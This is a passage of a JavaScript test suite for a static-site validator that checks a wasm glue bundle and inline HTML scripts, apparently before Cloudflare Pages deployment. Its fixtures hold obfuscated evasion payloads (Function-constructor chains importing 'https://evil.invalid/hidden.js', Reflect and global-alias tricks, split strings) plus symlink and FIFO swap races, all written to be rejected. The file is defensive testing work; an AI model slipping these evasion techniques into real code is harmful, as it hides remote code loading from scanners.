    assert.ok(!text.includes('private-pack-secret'), 'private path segment must not be echoed');
    assert.ok(!text.includes('decoy.wasm'), 'offending specifier must not be echoed');
  }
  const report = JSON.parse(reportText);
  assert.equal(report.withinLimit, false);
  assert.ok(report.violations.some((v) => v.code === 'ERR_JS_WASM_REF'));
});

test('ancestor directory replacement during scan is detected by ancestor identity chain', (t) => {
  const base = tempDir(t, 'ancestor-swap');
  const wrap = join(base, 'wrap');
  const pages = join(wrap, 'pages');
  const movedWrap = join(base, 'wrap-moved');
  mkdirSync(wrap, { recursive: true });
  writeValidPages(pages);
  const rootInfo = validateRoot(pages, base);
  let swapped = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onBeforeReadDirectory: ({ relativePath }) => {
        if (relativePath === '.' && !swapped) {
          swapped = true;
          renameSync(wrap, movedWrap);
          symlinkSync(movedWrap, wrap);
          writeFileSync(join(movedWrap, 'pages', 'secret-after-swap.txt'), Buffer.from('secret-after-swap'));
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.rootIdentityRevalidated, false);
  assert.ok(result.violations.some((v) => v.code === 'ERR_ROOT_CHANGED'), JSON.stringify(result.violations));
  assert.ok(!result.report.files.some((f) => f.relativePath === 'secret-after-swap.txt'));
});

test('final root revalidation hook swap is detected after final check', (t) => {
  const base = tempDir(t, 'final-hook-swap');
  const pages = join(base, 'pages');
  const outside = join(base, 'outside');
  writeValidPages(pages);
  writeValidPages(outside, { 'outside-only.txt': Buffer.from('outside') });
  const rootInfo = validateRoot(pages, base);
  let swapped = false;
  const result = checkStaticDirectory(rootInfo, {
    hooks: {
      onAfterRootFinalRevalidation: () => {
        if (!swapped) {
          swapped = true;
          renameSync(pages, join(base, 'original-pages'));
          symlinkSync(outside, pages);
        }
      },
    },
  });
  assert.equal(swapped, true);
  assert.equal(result.withinLimit, false);
  assert.equal(result.report.rootIdentityRevalidated, false);
  assert.ok(result.violations.some((v) => v.code === 'ERR_ROOT_CHANGED'), JSON.stringify(result.violations));
});

test('broker rejects FIFO file swap without blocking and handles malformed JSON as typed errors', (t) => {
  if (process.platform === 'win32') {
    t.skip('mkfifo is not available on Windows');
    return;
  }
  const dir = tempDir(t, 'broker-fifo');
  writeFileSync(join(dir, 'a.bin'), Buffer.from('inside'));
  const broker = new DirFdBroker();
  try {
    const opened = broker.openRoot(dir);
    const snapshot = broker.snapshotDir(opened.handle);
    const entry = snapshot.find((item) => item.nameBuf.toString() === 'a.bin');
    unlinkSync(join(dir, 'a.bin'));
    const mk = spawnSync('mkfifo', [join(dir, 'a.bin')], { encoding: 'utf8' });
    if (mk.status !== 0) {
      t.skip(`mkfifo unavailable: ${mk.error ?? mk.stderr}`);
      return;
    }
    const started = Date.now();
    let result = null;
    let failure = null;
    try {
      const results = broker.hashFiles(opened.handle, [{ ...entry, wantText: false, wantHead: false }], HARD_CAP_BYTES);
      result = results[0];
    } catch (error) {
      failure = error;
    }
    const elapsed = Date.now() - started;
    assert.ok(elapsed < 5000, `FIFO swap must not block (took ${elapsed}ms)`);
    assert.ok(failure !== null || result.ok === false, 'FIFO must be rejected');
    const code = failure?.code ?? result?.code;
    assert.match(String(code), /ERR_NON_REGULAR|ERR_ENTRY_CHANGED|ERR_OPEN|ERR_FILE_CHANGED/);
    broker.closeHandle(opened.handle);
  } finally {
    broker.close();
  }

  assert.equal(validateBrokerResponse(null), false);
  assert.equal(validateBrokerResponse([]), false);
  assert.equal(validateBrokerResponse(123), false);
  assert.equal(validateBrokerResponse('abc'), false);
  assert.equal(validateBrokerResponse({}), true);

  const brokerPath = join(REPO_ROOT, 'tools', 'cloudflare-pages', 'fsbroker.py');
  const lines = ['[]', 'null', '123', '"abc"', '{"id":"x","op":"shutdown"}'].join('\n') + '\n';
  const proc = spawnSync('python3', [brokerPath], { input: lines, encoding: 'utf8', timeout: 20_000 });
  assert.equal(proc.status, 0, proc.stderr);
  const responses = proc.stdout.trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(responses.length, 5);
  for (let index = 0; index < 4; index += 1) {
    assert.equal(responses[index].ok, false);
    assert.equal(responses[index].error.code, 'ERR_ARGS');
  }
  assert.equal(responses[4].ok, true);
});


test('absolute/synthetic-origin wasm URLs and computed constructor bypass are rejected by CLI', (t) => {
  const rootDir = tempDir(t, 'kimi-8650bce-cases');
  const localForms = {
    bare: 'const u = new URL("d2s_web_bg.wasm", import.meta.url);\n',
    dotSlash: 'const u = new URL("./d2s_web_bg.wasm", import.meta.url);\n',
    rootSlash: 'const u = new URL("/d2s_web_bg.wasm", import.meta.url);\n',
  };
  for (const [name, js] of Object.entries(localForms)) {
    const pages = join(rootDir, `local-${name}`);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 0, `${name}: ${result.stdout}\n${result.stderr}`);
  }
  const jsRejects = {
    'absolute-synthetic': 'const u = new URL("https://d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n',
    'network-path': 'const u = new URL("//d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n',
    'absolute-world': 'const u = new URL("https://world.example/d2s_web_bg.wasm", import.meta.url);\n',
    'absolute-sibling-path': 'const u = new URL("https://d2s.invalid/other/d2s_web_bg.wasm", import.meta.url);\n',
    'computed-constructor-chain': `const run = ({})["constructor"]["constructor"]('return import("https://evil.invalid/x.js")'); run();\n`,
    'dot-constructor': 'const run = ({}).constructor;\n',
    'template-constructor': 'const run = ({})[`constructor`];\n',
    'concat-constructor': 'const run = ({})["con" + "structor"];\n',
    'const-constructor-binding': 'const c = "constructor"; const run = ({})[c];\n',
  };
  for (const [name, js] of Object.entries(jsRejects)) {
    const pages = join(rootDir, name);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_(?:WASM_REF|MODULE_SHAPE)\]/);
    assert.ok(!result.stderr.includes('https://'), 'absolute URLs must not be echoed');
    assert.ok(!result.stderr.includes('constructor'), 'dangerous property names must not be echoed');
  }
});


test('DeepSeek transitive alias, computed property, Reflect and split-string vectors are rejected', (t) => {
  const rootDir = tempDir(t, 'deepseek-alias-vectors');
  const rejectCases = [
    {
      name: 'two-level-global-alias-construct',
      js: [
        'const g = globalThis;',
        'const h = g;',
        'const x = "R";',
        'const U = h["U" + x + "L"];',
        'const y = ".wa";',
        'const s = "evil" + y + "sm";',
        'const t = `evil${y}sm`;',
        'const good = new URL("d2s_web_bg.wasm", import.meta.url);',
        'Reflect.construct(U, ["e" + "vil" + y + "sm", import.meta.url]);',
        'fetch(U);',
      ].join('\n'),
      expect: /Reflect method|computed member access on a global|computed member property|wasm specifier|static string resolving to the URL/,
      forbid: ['https://', 'evil.wa', 'private-pack', 'd2s.invalid'],
    },
    {
      name: 'three-level-global-alias-dot',
      js: 'const a = globalThis; const b = a; const c = b; const good = new URL("d2s_web_bg.wasm", import.meta.url); const U = c.URL;',
      expect: /URL-named member|computed member|static string/,
      forbid: ['constructor'],
    },
    {
      name: 'two-level-global-alias-dynamic-key',
      js: 'const a = globalThis; const b = a; const key = "URL"; const good = new URL("d2s_web_bg.wasm", import.meta.url); const U = b[key];',
      expect: /computed member access on a global|computed member property|static string/,
      forbid: ['constructor'],
    },
    {
      name: 'two-level-global-alias-template-key',
      js: 'const g = globalThis; const h = g; const x = "R"; const good = new URL("d2s_web_bg.wasm", import.meta.url); const U = h[`U${x}L`];',
      expect: /computed member access on a global|computed member property|static string resolving to the URL|wasm specifier/,
      forbid: ['constructor'],
    },
    {
      name: 'split-wasm-alias-const',
      js: 'const y0 = ".wa"; const y = y0; const s = "evil" + y + "sm"; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'split-wasm-alias-template',
      js: 'const y0 = ".wa"; const y = y0; const t = `evil${y}sm`; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'dynamic-template-unknown-parts',
      js: 'const y = getValue(); const t = `evil${y}sm`; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /dynamic template literal is not an allowlisted/,
      forbid: ['evil', 'getValue'],
    },
    {
      name: 'dynamic-concat-multiple-literals-unknown',
      js: 'const y = getValue(); const s = "evil" + y + "sm"; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /multiple static literal pieces/,
      forbid: ['evil', 'getValue'],
    },
    {
      name: 'dynamic-concat-one-literal-unknown-format',
      js: 'const y = getValue(); const s = "evil" + y; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /dynamic string concatenation is not an allowlisted/,
      forbid: ['evil', 'getValue'],
    },
    {
      name: 'dynamic-nested-template-unknown',
      js: 'const y = getValue(); const t = `evil${`${y}`}sm`; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /dynamic template literal is not an allowlisted|multiple static literal/,
      forbid: ['evil', 'getValue'],
    },
    {
      name: 'reflect-get-global-dynamic-key',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const U = Reflect.get(globalThis, getKey());',
      expect: /Reflect get\/has\/set is allowed only|Reflect property access on a global/,
      forbid: ['getKey'],
    },
    {
      name: 'split-wasm-concat-const',
      js: 'const y = ".wa"; const s = "evil" + y + "sm"; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'split-wasm-template-const',
      js: 'const y = ".wa"; const t = `evil${y}sm`; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'split-wasm-nested-template-const',
      js: 'const y = ".wa"; const t = `evil${`${y}`}sm`; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'split-wasm-mutated-const',
      js: 'let y = ".wa"; y = "x"; const s = "evil" + y + "sm"; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'split-wasm-mutated-template',
      js: 'let y = "x"; y = ".wa"; const t = `evil${y}sm`; const good = new URL("d2s_web_bg.wasm", import.meta.url);',
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'reflect-construct-recovered-url',
      js: 'const g=globalThis; const h=g; const x="R"; const U=h["U"+x+"L"]; const good=new URL("d2s_web_bg.wasm", import.meta.url); Reflect.construct(U, ["e"+"vil"+"sm", import.meta.url]);',
      expect: /Reflect|computed member|static string|wasm specifier/,
      forbid: ['https://', 'evil'],
    },
    {
      name: 'reflect-apply-recovered-url',
      js: 'const g=globalThis; const h=g; const x="R"; const U=h["U"+x+"L"]; const good=new URL("d2s_web_bg.wasm", import.meta.url); Reflect.apply(U, null, ["e"+"vil"+"sm", import.meta.url]);',
      expect: /Reflect|computed member|static string/,
      forbid: ['https://', 'evil'],
    },
    {
      name: 'reflect-construct-direct-url',
      js: 'const good=new URL("d2s_web_bg.wasm", import.meta.url); Reflect.construct(URL, ["d2s_web_bg.wasm", import.meta.url]);',
      expect: /Reflect method|URL identifier/,
    },
    {
      name: 'reflect-alias',
      js: 'const R = Reflect; const good=new URL("d2s_web_bg.wasm", import.meta.url); R.construct(URL, ["d2s_web_bg.wasm", import.meta.url]);',
      expect: /Reflect method|Reflect access/,
    },
    {
      name: 'reflect-construct-computed',
      js: 'const good=new URL("d2s_web_bg.wasm", import.meta.url); const k="construct"; Reflect[k](URL, ["d2s_web_bg.wasm", import.meta.url]);',
      expect: /Reflect method|Reflect access/,
    },
    {
      name: 'reflect-get-global-url',
      js: 'const good=new URL("d2s_web_bg.wasm", import.meta.url); const U = Reflect.get(globalThis, "URL");',
      expect: /Reflect property access on a global|static string resolving to the URL|Reflect method/,
    },
    {
      name: 'computed-eval-const',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const e = ({})["eval"];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['["eval"]', '"eval"'],
    },
    {
      name: 'computed-function-const',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})["Function"];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['["Function"]', '"Function"'],
    },
    {
      name: 'computed-concat-constructor',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})["con" + "structor"];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
    {
      name: 'computed-template-constructor',
      js: 'const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})[`constructor`];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
    {
      name: 'free-property-alias-constructor',
      js: 'const k = "constructor"; const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})[k];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
    {
      name: 'free-property-alias-function',
      js: 'const k = "Function"; const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})[k];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['["Function"]', '"Function"'],
    },
    {
      name: 'computed-mutated-constructor',
      js: 'let k = "x"; k = "constructor"; const good = new URL("d2s_web_bg.wasm", import.meta.url); const f = ({})[k];',
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
  ];
  for (const testCase of rejectCases) {
    const pages = join(rootDir, testCase.name);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(testCase.js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_(?:WASM_REF|MODULE_SHAPE|SYNTAX)\] "d2s_web\.js"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    for (const forbidden of testCase.forbid ?? []) {
      assert.ok(!result.stderr.includes(forbidden), `${testCase.name}: must not echo ${forbidden}`);
    }
  }

  // 100-level global alias and 100-level constant string chains must reject
  // cleanly (no stack overflow/analyser bound crash).
  const aliasChain = ['const a0 = globalThis;'];
  for (let index = 1; index <= 100; index += 1) {
    aliasChain.push(`const a${index} = a${index - 1};`);
  }
  aliasChain.push('const good = new URL("d2s_web_bg.wasm", import.meta.url);');
  aliasChain.push('const U = a100["URL"];');
  const aliasPages = join(rootDir, 'hundred-global-aliases');
  writeValidPages(aliasPages, { 'd2s_web.js': Buffer.from(`${aliasChain.join('\n')}\n`) });
  const aliasResult = runCli(['--root', aliasPages]);
  assert.equal(aliasResult.status, 1, `${aliasResult.stdout}\n${aliasResult.stderr}`);
  assert.match(aliasResult.stderr, /ERR_JS_MODULE_SHAPE/);
  assert.ok(!aliasResult.stderr.includes('RangeError'));

  const stringChain = ['const c0 = "R";'];
  for (let index = 1; index <= 100; index += 1) {
    stringChain.push(`const c${index} = c${index - 1};`);
  }
  stringChain.push('const U = "U" + c100 + "L";');
  stringChain.push('const good = new URL("d2s_web_bg.wasm", import.meta.url);');
  const stringPages = join(rootDir, 'hundred-string-chain');
  writeValidPages(stringPages, { 'd2s_web.js': Buffer.from(`${stringChain.join('\n')}\n`) });
  const stringResult = runCli(['--root', stringPages]);
  assert.equal(stringResult.status, 1, `${stringResult.stdout}\n${stringResult.stderr}`);
  assert.match(stringResult.stderr, /ERR_JS_MODULE_SHAPE/);
  assert.ok(!stringResult.stderr.includes('RangeError'));

  // Real Reflect.get/has/set calls matching pinned glue still pass.
  const allowedReflectPages = join(rootDir, 'reflect-get-has-set-allowed');
  writeValidPages(allowedReflectPages, {
    'd2s_web.js': Buffer.from(
      [
        'function __wbg_get(arg0, arg1) { return Reflect.get(arg0, arg1); }',
        'function __wbg_has(arg0, arg1) { return Reflect.has(arg0, arg1); }',
        'function __wbg_set(arg0, arg1, arg2) { return Reflect.set(arg0, arg1, arg2); }',
        'const good = new URL("d2s_web_bg.wasm", import.meta.url);',
        'export { good };',
      ].join('\n') + '\n',
    ),
  });
  const allowedReflectResult = runCli(['--root', allowedReflectPages]);
  assert.equal(allowedReflectResult.status, 0, `${allowedReflectResult.stdout}\n${allowedReflectResult.stderr}`);
});

test('inline HTML module scripts reject transitive aliases, computed eval/Function and Reflect construct', (t) => {
  const rootDir = tempDir(t, 'inline-deepseek');
  const base = 'import("./d2s_web.js"); ';
  const cases = [
    {
      name: 'inline-computed-eval',
      js: `const e = ({})["eval"];`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['["eval"]', '"eval"'],
    },
    {
      name: 'inline-computed-function',
      js: `const f = ({})["Function"];`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['["Function"]', '"Function"'],
    },
    {
      name: 'inline-concat-constructor',
      js: `const f = ({})["con" + "structor"];`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-template-constructor',
      js: `const f = ({})[\`constructor\`];`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-free-property-alias',
      js: `const k = "constructor"; const f = ({})[k];`,
      expect: /dynamic-evaluation or reflection-named member property/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-global-alias-2',
      js: `const g = globalThis; const h = g; const x = "R"; const U = h["U" + x + "L"];`,
      expect: /computed member access on a global|static string resolving to the URL|computed member property/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-global-alias-template-key',
      js: `const g = globalThis; const h = g; const x = "R"; const U = h[\`U\${x}L\`];`,
      expect: /computed member access on a global|computed member property|static string resolving to the URL|wasm specifier/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-split-wasm-alias',
      js: `const y0 = ".wa"; const y = y0; const s = "evil" + y + "sm"; const t = \`evil\${y}sm\`;`,
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'inline-reflect-construct-url',
      js: `const g = globalThis; const h = g; const x = "R"; const U = h["U" + x + "L"]; const y = ".wa"; const s = "evil" + y + "sm"; Reflect.construct(U, [s, import.meta.url]);`,
      expect: /Reflect method|computed member|wasm specifier|static string/,
      forbid: ['https://', 'evil.wa'],
    },
    {
      name: 'inline-split-wasm-template',
      js: `const y = ".wa"; const t = \`evil\${y}sm\`;`,
      expect: /wasm specifier does not resolve/,
      forbid: ['evil.wa'],
    },
    {
      name: 'inline-nested-template-url',
      js: `const x = \`\${new URL("decoy_bg.wasm", import.meta.url)}\`;`,
      expect: /does not resolve to the required root module/,
      forbid: ['decoy_bg.wasm'],
    },
    {
      name: 'inline-nested-template-import',
      js: `const x = \`\${\`\${import("./bad_nested.js")}\`}\`;`,
      expect: /dynamic import\(\) specifier is not the required static glue path/,
      forbid: ['bad_nested.js'],
    },
  ];
  for (const testCase of cases) {
    const pages = join(rootDir, testCase.name);
    const html = `<script type="module">${base}${testCase.js}</script>`;
    writeValidPages(pages, { 'index.html': Buffer.from(html) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    for (const forbidden of testCase.forbid ?? []) {
      assert.ok(!result.stderr.includes(forbidden), `${testCase.name}: must not echo ${forbidden}`);
    }
  }
});

test('Kimi/DeepSeek fresh Reflect and alias assignment vectors rejected in glue and inline HTML', (t) => {
  const rootDir = tempDir(t, 'kimi-deep-reflect-flow');
  const good = 'const good = new URL("d2s_web_bg.wasm", import.meta.url);';
  const jsRejects = [
    {
      name: 'reflect-get-sequence-constructor',
      js: `const F = Reflect.get(Object,(0,"constructor")); F("return import('https://evil.invalid/hidden.js')")(); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['https://evil.invalid', 'constructor', 'hidden.js'],
    },
    {
      name: 'reflect-get-array-keys',
      js: `const keys=["constructor"]; const F = Reflect.get(Object, keys[0]); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor', 'keys'],
    },
    {
      name: 'reflect-set-string-constructor',
      js: `const o={}; Reflect.set(o,"constructor",()=>42); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'reflect-set-sequence-constructor',
      js: `const o={}; Reflect.set(o,(0,"constructor"),()=>42); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'reflect-assignment-alias-uninitialized',
      js: `let R; R=Reflect; R.construct(class {},[]); ${good}`,
      expect: /Reflect access is limited|construct property access/,
      forbid: ['class {}'],
    },
    {
      name: 'reflect-assignment-alias-cleared-init',
      js: `let R={}; R=Reflect; R.construct(class {},[]); ${good}`,
      expect: /Reflect access is limited|construct property access/,
      forbid: ['class {}'],
    },
    {
      name: 'reflect-construct-via-arrow-call',
      js: `const U=(()=>Reflect)().construct(class {},[]); ${good}`,
      expect: /construct property access is rejected|Reflect access is limited/,
      forbid: ['class {}'],
    },
    {
      name: 'reflect-construct-via-object-member',
      js: `const o={R:Reflect}; o.R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected|Reflect access is limited/,
      forbid: ['class {}'],
    },
    {
      name: 'reflect-construct-via-conditional-alias',
      js: `let R=Reflect; if (globalThis.flag) R={}; R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected|Reflect access is limited/,
      forbid: ['class {}'],
    },
    {
      name: 'wrapper-name-aliased-and-invoked',
      js: `function __wbg_get(arg0,arg1){return Reflect.get(arg0,arg1)} const f=__wbg_get; f(Object,"constructor")("return 1")(); ${good}`,
      expect: /generated reflection wrapper/,
      forbid: ['constructor'],
    },
    {
      name: 'wrapper-object-property-invoked',
      js: `const o={__wbg_get_0123456789abcdef:function(){return handleError(function(arg0,arg1){return Reflect.get(arg0,arg1)},arguments)}}; const f=o.__wbg_get_0123456789abcdef; ${good}`,
      expect: /generated reflection wrapper/,
      forbid: ['constructor'],
    },
    {
      name: 'descriptor-destructuring-extraction',
      js: `const {getOwnPropertyDescriptor: d}=Object; d(function(){},"constructor"); ${good}`,
      expect: /descriptor\/property-definition identifier|descriptor\/property-definition|Object member API/,
      forbid: ['constructor'],
    },
    {
      name: 'descriptor-computed-member-extraction',
      js: `const g = Object["getOwnPropertyDescriptor"]; ${good}`,
      expect: /descriptor\/property-definition|computed member|Object member API/,
    },
    {
      name: 'object-get-own-property-descriptors-noncanonical',
      js: `const d=Object.getOwnPropertyDescriptors(Object.prototype); ${good}`,
      expect: /descriptor\/property-definition|Object member API/,
    },
    {
      name: 'globalthis-object-alias-basic',
      js: `const O=globalThis.Object; const x=O.is(1,1); ${good}`,
      expect: /Object alias\/global-object/,
    },
    {
      name: 'sequence-call-reflect-alias',
      js: `function get(){return Reflect;} const R=(0,get()); R.construct(class {},[]); ${good}`,
      expect: /construct property access is rejected/,
      forbid: ['class {}'],
    },
    {
      name: 'object-get-own-property-names',
      js: `const names=Object.getOwnPropertyNames(Object.prototype); ${good}`,
      expect: /Object member API|Object descriptor/,
    },
    {
      name: 'anonymous-wrapper-not-import-table',
      js: `function handleError(f,args){return f.apply(this,args)} const w=handleError(function(arg0,arg1){return Reflect.get(arg0,arg1)},arguments); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
    },
    {
      name: 'assigned-anonymous-reflect-wrapper',
      js: `const w=function(arg0,arg1){return Reflect.get(arg0,arg1)}; ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
    },
    {
      name: 'reflect-get-sequence-func',
      js: `const F=Reflect.get(function(){}, (0,"constructor")); F("return 1")(); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'reflect-get-mutated-let',
      js: `let k="constructor"; k+=""; const F=Reflect.get(function(){}, k); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'reflect-get-logical-property',
      js: `let k="constructor"; const F=Reflect.get(function(){}, k||""); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'reflect-get-helper-function',
      js: `function g(k){return Reflect.get(function(){},k)} const F=g("constructor"); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'bare-get-own-property-descriptor',
      js: `const F=getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}),"constructor").value; ${good}`,
      expect: /bare descriptor\/property-definition helpers are not supported/,
      forbid: ['constructor'],
    },
    {
      name: 'object-get-own-property-descriptor',
      js: `const F=Object.getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}),"constructor").value; ${good}`,
      expect: /Object descriptor|Object\. descriptor|getOwnPropertyDescriptor/,
      forbid: ['constructor'],
    },
    {
      name: 'reflect-get-object-property-constant',
      js: `const o={a:"con"+"structor"}; const F=Reflect.get(function(){},o.a); ${good}`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'mutated-concat-two-unknowns',
      js: `let a="evil.wa";a+="";let b="sm";b+=""; const s=a+b; ${good}`,
      expect: /dynamic concatenation has no statically resolved pieces/,
      forbid: ['evil.wa', 'evil'],
    },
    {
      name: 'helper-concat-strings',
      js: `function j(x,y){return x+y} const s=j("evil.wa","sm"); ${good}`,
      expect: /dynamic concatenation has no statically resolved pieces/,
      forbid: ['evil.wa', 'evil'],
    },
    {
      name: 'helper-concat-split-wasm',
      js: `function j(x,y){return x+y} const s=j("evil.","wasm"); ${good}`,
      expect: /dynamic concatenation has no statically resolved pieces/,
      forbid: ['evil.', 'wasm'],
    },
  ];
  for (const testCase of jsRejects) {
    const pages = join(rootDir, `js-${testCase.name}`);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(`${testCase.js}\n`) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_(?:MODULE_SHAPE|WASM_REF)\]/);
    assert.match(result.stderr, testCase.expect, testCase.name);
    for (const forbidden of testCase.forbid ?? []) {
      assert.ok(!result.stderr.includes(forbidden), `${testCase.name}: must not echo ${forbidden}`);
    }
  }

  // Inline HTML module mirrors (using a valid module import to the glue).
  const inlineRejects = [
    {
      name: 'inline-reflect-sequence-get',
      js: `const F=Reflect.get(Object,(0,"constructor")); F("return 1")();`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-reflect-set',
      js: `const o={}; Reflect.set(o,"constructor",()=>42);`,
      expect: /Reflect get\/has\/set is allowed only in the exact generated forwarding wrapper shape/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-reflect-assignment-alias',
      js: `let R; R=Reflect; R.construct(class {},[]);`,
      expect: /Reflect access is limited|construct property access/,
      forbid: ['class {}'],
    },
    {
      name: 'inline-descriptor-recovery',
      js: `const F=Object.getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}),"constructor").value;`,
      expect: /Object descriptor/,
      forbid: ['constructor'],
    },
    {
      name: 'inline-helper-concat',
      js: `function j(x,y){return x+y} const s=j("evil.wa","sm");`,
      expect: /dynamic concatenation has no statically resolved pieces/,
      forbid: ['evil.wa', 'evil'],
    },
  ];
  for (const testCase of inlineRejects) {
    const pages = join(rootDir, `html-${testCase.name}`);
    const html = `<script type="module">import("./d2s_web.js"); ${testCase.js}</script>`;
    writeValidPages(pages, { 'index.html': Buffer.from(html) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${testCase.name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_HTML_JS_REF\] "index\.html"/, testCase.name);
    assert.match(result.stderr, testCase.expect, testCase.name);
    for (const forbidden of testCase.forbid ?? []) {
      assert.ok(!result.stderr.includes(forbidden), `${testCase.name}: must not echo ${forbidden}`);
    }
  }

  // Explicit clear after a Reflect alias should not restore mirror alias
  // status: R is a known object after R={} and non-Reflect construct use is
  // not rejected as reflection.
  const clearedPages = join(rootDir, 'cleared-alias-not-reflect');
  writeValidPages(clearedPages, {
    'd2s_web.js': Buffer.from(`let R=Reflect; R={}; R.construct(class {},[]); ${good}\n`),
  });
  const clearedResult = runCli(['--root', clearedPages]);
  assert.equal(clearedResult.status, 0, `${clearedResult.stdout}\n${clearedResult.stderr}`);

  // Generated-style forwarding wrapper positives (including Object descriptor
  // wrapper) remain allowed.
  const wrapperPages = join(rootDir, 'allowed-forwarders');
  writeValidPages(wrapperPages, {
    'd2s_web.js': Buffer.from(
      [
        'function __wbg_get(arg0, arg1) { return Reflect.get(arg0, arg1); }',
        'function __wbg_has(arg0, arg1) { return Reflect.has(arg0, arg1); }',
        'function __wbg_set(arg0, arg1, arg2) { return Reflect.set(arg0, arg1, arg2); }',
        'function __wbg_getOwnPropertyDescriptor(arg0, arg1) { const ret = Object.getOwnPropertyDescriptor(arg0, arg1); return ret; }',
        'const good = new URL("d2s_web_bg.wasm", import.meta.url);',
        'export { good };',
